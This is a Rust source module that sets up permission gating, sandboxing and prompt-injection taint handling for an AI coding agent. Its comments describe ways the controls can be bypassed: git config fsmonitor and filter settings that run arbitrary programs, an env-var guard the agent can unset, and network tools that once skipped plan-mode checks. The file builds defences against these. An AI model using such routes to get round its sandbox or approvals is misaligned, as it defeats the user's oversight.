//! Security boundary for tool execution.
//!
//! `PermissionGate` is the decision point every tool call must pass through
//! before `Tool::execute` runs; `ConfirmationGate` is the real (prompting)
//! implementation. `ExecutionConfiner` is the hook for OS-level process
//! confinement (Landlock + seccomp-bpf) — its real implementation,
//! `LandlockConfiner`, and `NoopConfiner` (its no-op fallback) both live
//! in the `aivyx-confine` crate now, re-exported here so every existing
//! call site in this workspace keeps working unchanged. See that crate's
//! own README for the confinement contract itself. The prompt-injection
//! phrase-list tripwire (`scan_for_injection_markers`, `InjectionFinding`,
//! `InjectionTaint`) similarly now lives in the `aivyx-injection-guard`
//! crate, re-exported here the same way — extracted 2026-09-05 so `aivyx`
//! (the flagship Personal Assistant) can share the same primitive.

use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};

use async_trait::async_trait;
use aivyx_confine::{is_bare_pattern, is_basename_glob_match};

mod confirmation;
mod editor_approval;
pub use aivyx_confine::{
    ConfineOptions, ExecutionConfiner, NoopConfiner, default_confiner, default_confiner_with_options,
    kill_process_group,
};
#[cfg(all(feature = "sandbox-backend", target_os = "linux"))]
pub use aivyx_confine::LandlockConfiner;
pub use aivyx_injection_guard::{InjectionFinding, InjectionTaint, scan_for_injection_markers};
pub use confirmation::{ConfirmationGate, injection_pause_denial};

/// The session IPC variables `LandlockConfiner` removes from every
/// confined command — a copy of `aivyx-confine`'s own `SCRUBBED_ENV_VARS`,
/// which that crate doesn't export. Keep the two in step when bumping
/// aivyx-confine. Drift fails safe: a variable confine scrubs that is
/// missing here just stays scrubbed even with `allow_unix_sockets`.
const SESSION_IPC_VARS: &[&str] = &[
    "DBUS_SESSION_BUS_ADDRESS",
    "XDG_RUNTIME_DIR",
    "SSH_AUTH_SOCK",
    "GPG_AGENT_INFO",
    "WAYLAND_DISPLAY",
    "DISPLAY",
];

/// The confiner every aivyx-coder command spawn goes through:
/// `default_confiner_with_options`, plus one thing of our own. With
/// `allow_unix_sockets`, the session IPC variables `LandlockConfiner`
/// scrubs are handed back (the caller's explicit value on the command,
/// else this process's own), since the reason to opt into Unix sockets is
/// reaching ssh-agent, gpg-agent, D-Bus or a display — none of which a
/// command can find without them. Without the opt-out they stay scrubbed.
pub fn build_confiner(
    cwd: &Path,
    extra_read_paths: &[PathBuf],
    deny_paths: &[PathBuf],
    options: ConfineOptions,
) -> Arc<dyn ExecutionConfiner> {
    let parent_env = SESSION_IPC_VARS
        .iter()
        .filter_map(|var| std::env::var_os(var).map(|value| (*var, value)))
        .collect();
    build_confiner_with_parent_env(cwd, extra_read_paths, deny_paths, options, parent_env)
}

/// `build_confiner` with this process's environment passed in, so tests
/// don't have to mutate the real one.
fn build_confiner_with_parent_env(
    cwd: &Path,
    extra_read_paths: &[PathBuf],
    deny_paths: &[PathBuf],
    options: ConfineOptions,
    parent_env: Vec<(&'static str, std::ffi::OsString)>,
) -> Arc<dyn ExecutionConfiner> {
    let restore = options.allow_unix_sockets;
    let inner = default_confiner_with_options(cwd, extra_read_paths, deny_paths, options);
    let inner = if restore {
        Arc::new(RestoreSessionIpcEnv { inner, parent_env })
    } else {
        inner
    };
    let inner = if has_sandbox() {
        Arc::new(MarkSandboxed { inner }) as Arc<dyn ExecutionConfiner>
    } else {
        inner
    };
    Arc::new(MarkNoFieldNotes { inner })
}

/// Set to `"1"` on every command `build_confiner` confines -- each command
/// the model or the project runs (`run_command`, `run_shell`, the REPL,
/// git tools and their hooks, MCP and LSP servers, tests and checks), in
/// every mode -- so an `aivyx-coder notes approve` among them is refused
/// by the CLI's guard: only the operator changes field notes. Set last, so
/// a command's own `env` (an `allowed_commands` entry, a secret handle)
/// can't override it. A guard against accidental or naive use: the
/// process can unset it (`env -u`); the hard barrier is the sandbox
/// keeping writes out of coder's state directory.
pub const NO_FIELD_NOTES_ENV: &str = "AIVYX_CODER_NO_FIELD_NOTES";

/// Set to `"1"` beside `NO_FIELD_NOTES_ENV`, so that a program which is
/// only for the user can tell. Aivyx Wardcorn's `wardcorn` command refuses to
/// run with it. The same kind of guard: the sandbox is the barrier.
pub const AGENT_COMMAND_ENV: &str = "AIVYX_AGENT_COMMAND";

struct MarkNoFieldNotes {
    inner: Arc<dyn ExecutionConfiner>,
}

impl ExecutionConfiner for MarkNoFieldNotes {
    fn confine(&self, command: tokio::process::Command) -> tokio::process::Command {
        let mut command = self.inner.confine(command);
        command.env(NO_FIELD_NOTES_ENV, "1").env(AGENT_COMMAND_ENV, "1");
        command
    }
}

/// Set (to `"landlock"`) on every command `build_confiner` confines in a
/// build with the real sandbox, so a caller can tell afterwards that a
/// failure may be the sandbox's doing (see `is_sandboxed`), and the
/// command itself can tell it runs confined.
pub const SANDBOX_ENV: &str = "AIVYX_CODER_SANDBOX";

/// Whether this build confines commands with the real sandbox: every
/// command `build_confiner`'s confiner confines is then `is_sandboxed`.
pub fn has_sandbox() -> bool {
    cfg!(all(feature = "sandbox-backend", target_os = "linux"))
}

/// Whether `command` was confined by `build_confiner`'s real sandbox
/// (it carries `SANDBOX_ENV`). `false` for `NoopConfiner` and for builds
/// without `sandbox-backend`.
pub fn is_sandboxed(command: &tokio::process::Command) -> bool {
    command
        .as_std()
        .get_envs()
        .any(|(key, value)| key == SANDBOX_ENV && value.is_some())
}

struct MarkSandboxed {
    inner: Arc<dyn ExecutionConfiner>,
}

impl ExecutionConfiner for MarkSandboxed {
    fn confine(&self, command: tokio::process::Command) -> tokio::process::Command {
        let mut command = self.inner.confine(command);
        command.env(SANDBOX_ENV, "landlock");
        command
    }
}

struct RestoreSessionIpcEnv {
    inner: Arc<dyn ExecutionConfiner>,
    parent_env: Vec<(&'static str, std::ffi::OsString)>,
}

impl ExecutionConfiner for RestoreSessionIpcEnv {
    fn confine(&self, command: tokio::process::Command) -> tokio::process::Command {
        // What the caller set (or removed) on the command itself, before
        // the inner confiner scrubs it.
        let explicit: Vec<(&'static str, Option<std::ffi::OsString>)> = SESSION_IPC_VARS
            .iter()
            .filter_map(|var| {
                command
                    .as_std()
                    .get_envs()
                    .find(|(key, _)| *key == std::ffi::OsStr::new(var))
                    .map(|(_, value)| (*var, value.map(|v| v.to_os_string())))
            })
            .collect();
        let mut command = self.inner.confine(command);
        for var in SESSION_IPC_VARS {
            let value = match explicit.iter().find(|(key, _)| key == var) {
                Some((_, value)) => value.clone(),
                None => self
                    .parent_env
                    .iter()
                    .find(|(key, _)| key == var)
                    .map(|(_, value)| value.clone()),
            };
            if let Some(value) = value {
                command.env(var, value);
            }
        }
        command
    }
}

/// What a tool is asking to do, described *before* any side effect happens.
#[derive(Debug, Clone)]
pub struct PermissionRequest {
    pub tool_name: String,
    pub action: ActionKind,
    pub target: PermissionTarget,
    pub arguments_preview: serde_json::Value,
    /// Human-renderable preview of the effect (e.g. a unified diff for a
    /// file write/edit). Computed by the tool, since only it has the old
    /// and new content — this crate and the UI treat it as an opaque string.
    pub preview: Option<String>,
    /// Structured before/after content for a file write/edit/delete, for
    /// consumers (e.g. an editor-approval integration) that want to render
    /// their own native diff view rather than a preformatted text blob.
    /// `None` when there's no meaningful structured content (a non-file
    /// action, or a file whose content can't be read as text — see
    /// `write_file`'s/`delete_file`'s own binary-file fallback).
    pub diff: Option<DiffContent>,
}

/// Structured before/after text for a file write/edit/delete.
/// `old_content` is empty for a brand-new file (nothing existed before).
#[derive(Debug, Clone)]
pub struct DiffContent {
    pub old_content: String,
    pub new_content: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum ActionKind {
    Read,
    Write,
    Execute,
    Delete,
    /// Mutates only the agent's own in-session state (e.g. the task list) —
    /// no filesystem, process, or network effect. Auto-allowed like `Read`,
    /// but kept distinct so a tool that touches the outside world can't
    /// honestly describe itself this way, and so audit logs don't record an
    /// internal state change as a "Read" of anything.
    Internal,
    /// A tool that reaches outside the local session/filesystem to the
    /// network (web_fetch, web_search). Kept distinct from `Read` so
    /// plan-mode's "read-only" guarantee and autonomous-mode's
    /// injection-taint pause both actually apply to it — before this
    /// variant existed, these tools declared themselves `Read` and hit
    /// the same auto-allow fast path as truly side-effect-free actions,
    /// bypassing both checks. Still auto-allowed in plain interactive use
    /// once it survives those two checks — this is not a new confirmation
    /// prompt for ordinary use.
    Network,
    /// A tool call dispatched to an external MCP (Model Context Protocol)
    /// server — arbitrary, user-configured third-party code whose actual
    /// behavior this project can't verify, regardless of anything the
    /// server itself claims (e.g. MCP's optional, advisory `readOnlyHint`
    /// annotation). Always confirm-gated, uniformly: there is no case where
    /// this is treated as auto-allowed, unlike every other `ActionKind`.
    /// Kept distinct from `Write`/`Execute` so audit logs and the
    /// confirmation modal can honestly say "this is an MCP call," not
    /// mislabel it as a filesystem write or local command execution.
    McpTool,
    /// The agent proposing an update to its own global, cross-project
    /// preferences file (`remember_preference`). Always confirm-gated —
    /// like `McpTool`, this is uniformly never auto-allowed, and unlike
    /// every other `ActionKind`, a call is never satisfied *or* recorded
    /// by the Always-Allow cache even in interactive mode (see
    /// `ConfirmationGate::check`): the target description is a fixed
    /// constant string regardless of what content is actually being
    /// proposed, so caching it would silently bless every future,
    /// unreviewed rewrite after the first approval. Unconditionally
    /// denied under `--auto` for the same reason `McpTool` is — this
    /// file persists and applies to every future project, unlike an
    /// in-worktree edit `--auto`'s checkpoint/rollback safety net
    /// already covers.
    Memory,
    /// An already-approved interactive process (`repl_send`/`repl_stop`)
    /// continuing to talk to a process `repl_start` already put through
    /// the `Execute` tier. Auto-allowed like `Read`/`Internal` in Act
    /// mode, but — unlike them — checked *after* the plan-mode and
    /// autonomous-mode denial tiers in `ConfirmationGate::check`, not
    /// alongside them: an approval implied by an earlier `Execute` call
    /// must not let a live process keep accepting input once the user
    /// enters plan mode. Distinct from `Internal` (which is documented as
    /// "no filesystem, process, or network effect" — dishonest for a tool
    /// that writes to a live process's stdin) and from `Execute` (which
    /// would mean re-prompting on every send, defeating the point).
    ///
    /// Once the session is injection-flagged, input (the request's
    /// `preview`) asks every time: a live shell can do whatever a command
    /// can. Without a `preview` nothing is sent, and it stays allowed.
    Interact,
    /// Relocating or renaming a file or directory (`move_file`). Neither a
    /// pure `Write` (the old path stops existing) nor a pure `Delete` (the
    /// content survives, just at a new path) — kept distinct so the
    /// confirmation modal, audit log, and autonomous-mode gating can
    /// describe it honestly, the same reasoning `ActionKind::Delete`'s own
    /// doc comment already gives for not folding deletion into `Write`.
    Move,
    /// The agent persisting a fact under a topic (`memory_write`) or
    /// deleting one (`memory_forget`) — see `aivyx-tools`'
    /// `memory_write`/`memory_forget`. Unlike `Memory` (used only by
    /// `remember_preference`), the target here is the actual topic
    /// string, which genuinely varies per call — so, unlike `Memory`,
    /// this kind *does* participate in the Always-Allow cache, keyed on
    /// that exact topic. It shares `Memory`'s unconditional `--auto`
    /// denial, though: both persist content outside the project working
    /// tree, with no git checkpoint/rollback safety net to fall back on
    /// if an unattended run gets it wrong.
    PersistentMemory,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PermissionTarget {
    Path(PathBuf),
    Command { program: String, args: Vec<String> },
    Other(String),
    /// A move/rename's two endpoints. Kept structured (not folded into
    /// `Other(String)`) because `deny_paths` and the autonomous-mode
    /// worktree-boundary check both need real `PathBuf`s for *both* ends —
    /// approving `move a.rs b.rs` must not bless `move c.rs d.rs`, the same
    /// exact-target discipline `Command`'s cache key already documents.
    Move { from: PathBuf, to: PathBuf },
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PermissionDecision {
    Allow,
    AllowAlways,
    /// The optional reason is surfaced to the model in `ToolOutput::Denied`
    /// so it can adapt (plan mode, deny_paths, user refusal) instead of
    /// blindly retrying; `None` falls back to the executor's generic
    /// "permission denied" message.
    Deny(Option<String>),
}

/// Shared plan-mode flag: while active, the permission gate denies every
/// action that could mutate anything outside the agent's own session state,
/// and the agent withholds mutating tools from the model entirely. Toggled
/// only by the user (TUI keybinding / `--plan` startup flag), never by the
/// model — the whole point is that it doesn't depend on model cooperation.
///
/// `Relaxed` ordering throughout: no data is published through this flag; a
/// toggle racing one in-flight permission check by a single tool call is
/// acceptable, since the gate re-checks on every call.
#[derive(Debug, Clone, Default)]
pub struct PlanMode(Arc<AtomicBool>);

impl PlanMode {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn active(&self) -> bool {
        self.0.load(Ordering::Relaxed)
    }

    pub fn set_active(&self, active: bool) {
        self.0.store(active, Ordering::Relaxed);
    }

    /// Flips the mode and returns the *new* state.
    pub fn toggle(&self) -> bool {
        !self.0.fetch_xor(true, Ordering::Relaxed)
    }
}

/// Shared autonomous-mode flag: while active, `ConfirmationGate` resolves
/// every decision deterministically (pre-approved commands and in-worktree
/// edits allowed, everything else denied) instead of prompting — there is
/// no human to prompt. Set once at startup from the `--auto` CLI flag; not
/// expected to toggle mid-session (unlike `PlanMode`, no keybinding flips
/// it), but the same shared-flag shape keeps `ConfirmationGate`'s
/// consumption pattern uniform. See docs/superpowers/specs/
/// 2026-07-12-phase-11c-autonomous-loop-design.md.
///
/// `Relaxed` ordering, same rationale as `PlanMode`: no data is published
/// through this flag, so there is nothing for a stricter ordering to
/// synchronize.
#[derive(Debug, Clone, Default)]
pub struct AutonomousMode(Arc<AtomicBool>);

impl AutonomousMode {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn active(&self) -> bool {
        self.0.load(Ordering::Relaxed)
    }

    pub fn set_active(&self, active: bool) {
        self.0.store(active, Ordering::Relaxed);
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum UserResponse {
    Allow,
    AllowAlways,
    /// With the user's note on why, if they gave one; the model gets it
    /// with the denial.
    Deny(Option<String>),
}

/// Decides allow/deny for every tool call, uniformly, before `Tool::execute`
/// runs. The default (and only, this pass) backend prompts the user via a
/// `PermissionPrompter`; a future OS-enforced backend can implement this
/// same trait without the agent loop or `ToolExecutor` changing at all.
#[async_trait]
pub trait PermissionGate: Send + Sync {
    async fn check(&self, request: &PermissionRequest) -> PermissionDecision;

    /// `check` for a call the user has already approved as part of a
    /// whole run (a playbook's plan text, approved once): every deny tier
    /// still applies (deny_paths, the `.git` block, read-only paths, plan
    /// mode, the autonomous-mode denials, injection taint, the worktree
    /// boundary), and only where `check` would prompt is the call allowed
    /// without asking. Nothing is added to an Always-Allow cache.
    ///
    /// Default: exactly `check` — a gate with no prompt step has nothing to
    /// skip, and one that hasn't thought about pre-approval keeps prompting
    /// (or denying), never allowing more.
    async fn check_preapproved(&self, request: &PermissionRequest) -> PermissionDecision {
        self.check(request).await
    }

    /// Evicts any cached Always-Allow decision whose key matches `request`,
    /// if one exists. Called when history compaction drops the
    /// `ToolCall`/`ToolResult` pair that recorded an approval, so a call
    /// reconstructed from a now-dropped historical `ToolCall` and re-issued
    /// by the model can't silently keep running off a cached approval whose
    /// only record in the conversation is gone — see
    /// `aivyx-core`'s `agent::compact_if_needed`. Takes a `&PermissionRequest`
    /// (not some cache-internal key type) so the caller never has to
    /// reconstruct anything beyond what `Tool::permission_request` already
    /// produces — the exact same call that built the request being forgotten
    /// also built the one that cached it, which is what makes the two keys
    /// provably identical rather than merely "supposed to match."
    ///
    /// Default no-op: only `ConfirmationGate` maintains an Always-Allow
    /// cache; every other implementation (test doubles, autonomous-mode's
    /// unconditional-allow gates) has nothing to evict.
    fn forget_always_allow(&self, _request: &PermissionRequest) {}
}

/// The human-facing side of a `PermissionGate` decision — implemented by
/// `aivyx-tui` so a gate can pop a confirmation modal without depending on
/// the UI crate directly.
#[async_trait]
pub trait PermissionPrompter: Send + Sync {
    async fn prompt(&self, request: &PermissionRequest) -> UserResponse;
}

/// Lets a frontend forward a live terminal resize down to whatever
/// out-of-process session might care (e.g. a running `repl_start`
/// session's pty) without that frontend crate needing a dependency on
/// the tool crate that actually owns the session — the same decoupling
/// `PermissionPrompter` already provides for permission prompts.
/// `NoopResizeTarget` is the default no-op wherever no such session
/// exists (e.g. the ACP frontend, which has no real terminal to forward
/// a resize *from* in the first place).
pub trait ResizeTarget: Send + Sync {
    fn resize(&self, cols: u16, rows: u16);
}

pub struct NoopResizeTarget;

impl ResizeTarget for NoopResizeTarget {
    fn resize(&self, _cols: u16, _rows: u16) {}
}

/// This crate's own use of the shared `is_bare_pattern`/
/// `is_basename_glob_match` classification (see their doc comments in the
/// `aivyx-confine` crate) — needs the same "is this path under a denied
/// path" check `LandlockConfiner`'s own path-grant construction does,
/// which is why those two helpers are `pub` there rather than private to
/// its `confiner.rs`. This function itself, `path_is_denied`, is specific
/// to `ConfirmationGate::denied_path`'s permission-gate use and doesn't
/// exist in `aivyx-confine` — only the two helpers it calls are shared.
///
/// A `deny_paths` entry with a single path component (e.g. `.env`,
/// `*.pem`) is a basename-glob pattern, matched against `path`'s own file
/// name wherever it appears — not just at one fixed location. Every
/// other entry keeps the original exact-prefix `starts_with` check.
/// Classifying by component count (rather than a config-time flag) means
/// this function's signature never has to change: an entry only has a
/// single component in the first place when `aivyx-config`'s
/// `resolved_deny_paths` deliberately left it unresolved for exactly this
/// reason (see that function's own doc comment).
///
/// One documented edge case: a relative, non-`~`-prefixed entry that
/// doesn't exist on disk at resolve time (e.g. a stray trailing-slash
/// entry like `"secrets/"`) can reach here as an unresolved multi- or
/// single-component relative `PathBuf` depending on its shape, which may
/// not classify the way a human reading the raw config string would
/// expect. No default entry or documented usage triggers this — deny_paths
/// entries are meant to be absolute, `~`-prefixed, or bare basename
/// patterns.
pub fn path_is_denied(path: &Path, deny_paths: &[PathBuf]) -> bool {
    deny_paths.iter().any(|denied| {
        if is_bare_pattern(denied) {
            is_basename_glob_match(path, denied)
        } else {
            path.starts_with(denied)
        }
    })
}

/// True if `path` has a path component exactly equal to `.git` — i.e.
/// writing to it could write into git's own metadata directory (hooks,
/// `config`, filters, fsmonitor), regardless of whether `.git` is a real
/// directory or a gitfile (worktree/submodule pointer), and regardless of
/// how deeply nested the target is under it.
///
/// Deliberately component-based (`Path::components`), not a string
/// prefix/substring check: `.github/x` and a literal `.gitignore`/
/// `.gitattributes` file share the `.git` text prefix but are ordinary
/// tracked files, not git metadata, and must not false-positive. See
/// audit finding A1 (2026-10-02): a write to `<repo>/.git/config` or
/// `<repo>/.gitattributes` (defining `core.fsmonitor`/a `filter.<x>.clean`)
/// makes a later, unconfined git invocation (the pre-write checkpoint's
/// `git add -A`, `git_read`, `git_commit`) run an attacker-chosen program —
/// turning "may edit files" into "may run any program."
///
/// This relies on the caller having already resolved `path` the way
/// `aivyx-tools`' own tools do (`path_resolve::resolve`, which
/// symlink-canonicalizes) — which also yields the real on-disk casing, so
/// a path spelled `.GIT` on a case-insensitive filesystem is caught; one that
/// doesn't exist yet keeps its spelling, so case is ignored here as well.
pub fn touches_git_metadata(path: &Path) -> bool {
    path.components().any(|component| component.as_os_str().eq_ignore_ascii_case(".git"))
}

/// True if `path` is the user's global git config file (`~/.gitconfig`) or
/// anything under the global git config directory (`~/.config/git`) —
/// writing either lets the same hooks/filters/fsmonitor attack
/// `touches_git_metadata` blocks for one repo's `.git` work globally, for
/// every repository the agent (or the user) ever touches on this machine.
/// Resolved against the real home directory, same lookup as
/// `runs_code_later`; returns `false` if there's no resolvable home
/// directory at all.
///
/// Deliberately *not* implemented via `default_deny_paths()`/the shared
/// `deny_paths` list — see this predicate's own test module doc comment
/// in `lib.rs`'s `tests` module for why that would silently break every
/// confined git invocation on a machine with a global git config (audit
/// finding A1 item 2, 2026-10-02).
pub fn touches_global_git_config(path: &Path) -> bool {
    let Some(home) = directories::UserDirs::new().map(|dirs| dirs.home_dir().to_path_buf()) else {
        return false;
    };
    touches_global_git_config_inner(path, &home, xdg_config_home().as_deref())
}

/// `XDG_CONFIG_HOME` if it is absolute, matching how a shell or git itself
/// would treat it: an empty or relative one is not a usable override.
fn xdg_config_home() -> Option<PathBuf> {
    std::env::var_os("XDG_CONFIG_HOME").map(PathBuf::from).filter(|p| p.is_absolute())
}

/// `touches_global_git_config`'s real logic, taking `home`/`xdg_config_home`
/// explicitly so it's testable without mutating the process-global
/// `XDG_CONFIG_HOME` env var (a real race against any other test under
/// `cargo test`'s default multi-threaded runner). Covers `~/.gitconfig`,
/// anything under `~/.config/git`, **and** anything under
/// `$XDG_CONFIG_HOME/git` when `xdg_config_home` is set — git itself only
/// ever consults one of the latter two (whichever `XDG_CONFIG_HOME`
/// resolution picks), but this predicate deliberately covers both
/// unconditionally: failing toward blocking an extra, unreachable-by-git
/// path is safe, silently missing the one git would actually read is not.
fn touches_global_git_config_inner(path: &Path, home: &Path, xdg_config_home: Option<&Path>) -> bool {
    [home.join(".gitconfig"), home.join(".config/git")]
        .into_iter()
        .chain(xdg_config_home.map(|xdg| xdg.join("git")))
        .any(|place| is_at(path, &place))
}

/// If `path` resolves (relative to the real home directory, same lookup as
/// `aivyx-config`'s tilde expansion) to a shell-startup file, an XDG
/// autostart entry, or a systemd user unit, returns a short reason a human
/// can be shown before approving a write/delete/move to it — these run
/// code outside Landlock's confinement scope every time they're triggered
/// (a new shell, a login, a service start), not just within this session,
/// and Landlock only ever scopes *this* process's spawned children.
/// Returns `None` for anything else, including when there's no resolvable
/// home directory at all (nothing to flag) or `path` isn't under it.
///
/// Deliberately doesn't block the write — dotfile edits are a legitimate,
/// common request — only warns, so the human approving sees the real
/// consequence instead of a plain file write. See audit finding M1
/// (2026-10-02).
pub fn runs_code_later(path: &Path) -> Option<&'static str> {
    let home = directories::UserDirs::new()?.home_dir().to_path_buf();
    runs_code_later_in(path, &home, xdg_config_home().as_deref())
}

/// `runs_code_later`'s real logic, with the home and `$XDG_CONFIG_HOME`
/// passed in. Tools report resolved paths, so each place is also compared as
/// it resolves on disk: dotfiles are often links into a dotfiles folder, and
/// `/home` itself is a link on some systems.
fn runs_code_later_in(path: &Path, home: &Path, config: Option<&Path>) -> Option<&'static str> {
    const SHELL: &str = "runs every time you open a shell";
    const LOGIN: &str = "runs when you log in";
    const SERVICE: &str = "runs as a background service";
    /// Files under the home folder.
    const HOME_FILES: &[(&str, &str)] = &[
        (".bashrc", SHELL),
        (".bash_aliases", SHELL),
        (".zshrc", SHELL),
        (".zshenv", SHELL),
        (".bash_profile", LOGIN),
        (".bash_login", LOGIN),
        (".profile", LOGIN),
        (".zprofile", LOGIN),
        (".zlogin", LOGIN),
        (".xprofile", LOGIN),
        (".xinitrc", LOGIN),
        (".xsession", LOGIN),
        (".xsessionrc", LOGIN),
        (".bash_logout", "runs when you log out"),
        (".zlogout", "runs when you log out"),
    ];
    /// Files and folders under the config folder; everything in a folder counts.
    const CONFIG: &[(&str, &str)] = &[
        ("fish/config.fish", SHELL),
        ("fish/conf.d", SHELL),
        ("fish/functions", SHELL),
        ("autostart", LOGIN),
        ("environment.d", LOGIN),
        ("plasma-workspace/env", LOGIN),
        ("systemd/user", SERVICE),
    ];
    /// Other folders under the home folder.
    const HOME_FOLDERS: &[(&str, &str)] =
        &[(".local/share/systemd/user", SERVICE), ("Library/LaunchAgents", SERVICE)];

    let in_home = HOME_FILES.iter().chain(HOME_FOLDERS).map(|(name, why)| (home.join(name), *why));
    let in_config = std::iter::once(home.join(".config"))
        .chain(config.map(Path::to_path_buf))
        .flat_map(|dir| CONFIG.iter().map(move |(name, why)| (dir.join(name), *why)));
    in_home.chain(in_config).find(|(place, _)| is_at(path, place)).map(|(_, why)| why)
}

/// Whether `path` is `place` or inside it, as written, as `place` resolves on
/// disk, or as the target of a link that stands directly in it (a unit file
/// linked in from elsewhere).
fn is_at(path: &Path, place: &Path) -> bool {
    if path.starts_with(place) || path.starts_with(resolve_existing(place)) {
        return true;
    }
    std::fs::read_dir(place).is_ok_and(|entries| {
        entries
            .flatten()
            .filter(|entry| entry.file_type().is_ok_and(|kind| kind.is_symlink()))
            .any(|entry| entry.path().canonicalize().is_ok_and(|target| path.starts_with(target)))
    })
}

/// `path` with its longest existing part resolved.
fn resolve_existing(path: &Path) -> PathBuf {
    for ancestor in path.ancestors() {
        if let Ok(real) = ancestor.canonicalize() {
            return match path.strip_prefix(ancestor) {
                Ok(rest) if !rest.as_os_str().is_empty() => real.join(rest),
                _ => real,
            };
        }
    }
    path.to_path_buf()
}

/// A confirmation whose answer is for that one decision only, so frontends
/// never offer "always" allow/deny for it: a user-typed command (`/undo`,
/// `/redo`, `/commit`; nothing would be remembered anyway), a playbook
/// run (`playbook_run`: the approval is for the plan text shown, once, and
/// the executor forgets any "always" answer it gets) or input to a live
/// session (the gate asks about each one).
pub fn is_one_off_command(request: &PermissionRequest) -> bool {
    request.action == ActionKind::Interact
        || matches!(request.tool_name.as_str(), "commit" | "undo" | "redo" | "playbook_run")
}

/// `runs_code_later` scoped to a `PermissionRequest`: only meaningful for
/// `Write`/`Delete`/`Move` (a `Read` of a shell startup file has no
/// write-time consequence to warn about), and for `Move` checks the
/// destination first — the file that will actually exist and run at that
/// path afterward — falling back to the source so a move *out of* one of
/// these locations still surfaces a warning too. Shared by every frontend
/// (`aivyx-tui`'s permission modal, `aivyx-acp`'s `session/request_permission`)
/// so the warning text and "don't offer Always Allow for this" decision
/// stay identical regardless of which one is driving the session.
pub fn runs_code_later_for_request(request: &PermissionRequest) -> Option<&'static str> {
    if !matches!(
        request.action,
        ActionKind::Write | ActionKind::Delete | ActionKind::Move
    ) {
        return None;
    }
    match &request.target {
        PermissionTarget::Path(path) => runs_code_later(path),
        PermissionTarget::Move { from, to } => runs_code_later(to).or_else(|| runs_code_later(from)),
        PermissionTarget::Command { .. } | PermissionTarget::Other(_) => None,
    }
}

/// For a `Write`/`Delete`/`Move` whose path (either end of a move) lies
/// outside `project`, a short note for the approval prompt: checkpoints
/// and `/undo` only cover the project, so such a change can't be taken
/// back. `None` for anything else. Paths are compared as given — tools
/// report canonical absolute paths and frontends pass the canonical project
/// folder. Shared by every frontend, like `runs_code_later_for_request`.
pub fn outside_project_for_request(request: &PermissionRequest, project: &Path) -> Option<&'static str> {
    if !matches!(
        request.action,
        ActionKind::Write | ActionKind::Delete | ActionKind::Move
    ) {
        return None;
    }
    let outside = match &request.target {
        PermissionTarget::Path(path) => !path.starts_with(project),
        PermissionTarget::Move { from, to } => !from.starts_with(project) || !to.starts_with(project),
        PermissionTarget::Command { .. } | PermissionTarget::Other(_) => false,
    };
    outside.then_some("This is outside the project — /undo and checkpoints won't cover it.")
}

tokio::task_local! {
    /// The id of the model's tool call whose permission is being decided,
    /// set by the tool executor around the gate check, so a frontend can
    /// name that same call in its approval request (the ACP editor then
    /// shows one entry per call instead of two).
    pub static CURRENT_TOOL_CALL_ID: String;
}

/// A command line as a person should read it: each word quoted as one
/// POSIX shell word when it needs it, so `sh -c 'python3 -m unittest'`
/// doesn't look like several separate arguments to `sh`. Shared by every
/// frontend's approval prompt.
pub fn display_command(program: &str, args: &[String]) -> String {
    escape_invisible(
        &std::iter::once(program)
            .chain(args.iter().map(String::as_str))
            .map(shell_quote_word)
            .collect::<Vec<_>>()
            .join(" "),
    )
}

/// True for the invisible format characters (Unicode category Cf, plus the
/// variation selectors and the fillers that draw as blank): bidi overrides
/// and isolates, zero-width characters, the tag block. They render as
/// nothing, or reorder the text around them, so text a person approves must
/// not carry them raw. Everything `aivyx-pack`'s `describe::shown` covers,
/// and more.
pub fn is_invisible_format(c: char) -> bool {
    matches!(c as u32,
        0x00AD | 0x034F | 0x0600..=0x0605 | 0x061C | 0x06DD | 0x070F | 0x08E2
        | 0x115F | 0x1160 | 0x17B4 | 0x17B5 | 0x180B..=0x180F | 0x3164 | 0xFFA0
        | 0x200B..=0x200F | 0x202A..=0x202E | 0x2060..=0x206F | 0xFE00..=0xFE0F
        | 0xFEFF | 0xFFF9..=0xFFFB | 0x110BD | 0x1D173..=0x1D17A
        | 0xE0000..=0xE0FFF)
}

/// `text` with every invisible format character and control character shown
/// as an escape (`\u{202e}`, `\r`): a terminal obeys or drops those, so the
/// text signed wouldn't be the text run. Newlines, tabs and Windows line ends
/// are left alone: the approval prompts split a command on them.
pub fn escape_invisible(text: &str) -> String {
    let mut chars = text.chars().peekable();
    std::iter::from_fn(|| chars.next().map(|c| (c, chars.peek() == Some(&'\n'))))
        .map(|(c, ends_line)| {
            let control = c.is_control() && !matches!(c, '\n' | '\t') && !(c == '\r' && ends_line);
            if control || is_invisible_format(c) {
                c.escape_default().to_string()
            } else {
                c.to_string()
            }
        })
        .collect()
}

/// Quotes `word` as a single POSIX shell word if it needs it — empty, or
/// containing whitespace or a shell-meta character — single-quoted with the
/// standard `'` → `'\''` escape; otherwise returned as-is.
pub fn shell_quote_word(word: &str) -> String {
    let needs_quoting = word.is_empty()
        || word
            .chars()
            .any(|c| c.is_whitespace() || "'\"$`\\&|;()<>!*?[]{}~#".contains(c));
    if !needs_quoting {
        return word.to_string();
    }
    format!("'{}'", word.replace('\'', "'\\''"))
}

/// Denies every request. A safe stand-in wherever a `PermissionGate` is
/// required but no real one (e.g. `ConfirmationGate`) has been wired up
/// yet: since it fails closed, forgetting to swap it in later breaks a
/// tool call loudly instead of silently allowing it.
pub struct AlwaysDenyGate;

#[async_trait]
impl PermissionGate for AlwaysDenyGate {
    async fn check(&self, _request: &PermissionRequest) -> PermissionDecision {
        PermissionDecision::Deny(Some(
            "no permission gate is configured (fail-closed default)".to_string(),
        ))
    }
}

#[cfg(test)]
mod one_off_command_tests {
    use super::*;

    #[tokio::test]
    async fn check_preapproved_defaults_to_check() {
        let req = PermissionRequest {
            tool_name: "write_file".to_string(),
            action: ActionKind::Write,
            target: PermissionTarget::Path(std::path::PathBuf::from("/tmp/a")),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };
        assert_eq!(
            AlwaysDenyGate.check_preapproved(&req).await,
            AlwaysDenyGate.check(&req).await
        );
    }

    #[test]
    fn only_the_user_commands_are_one_off() {
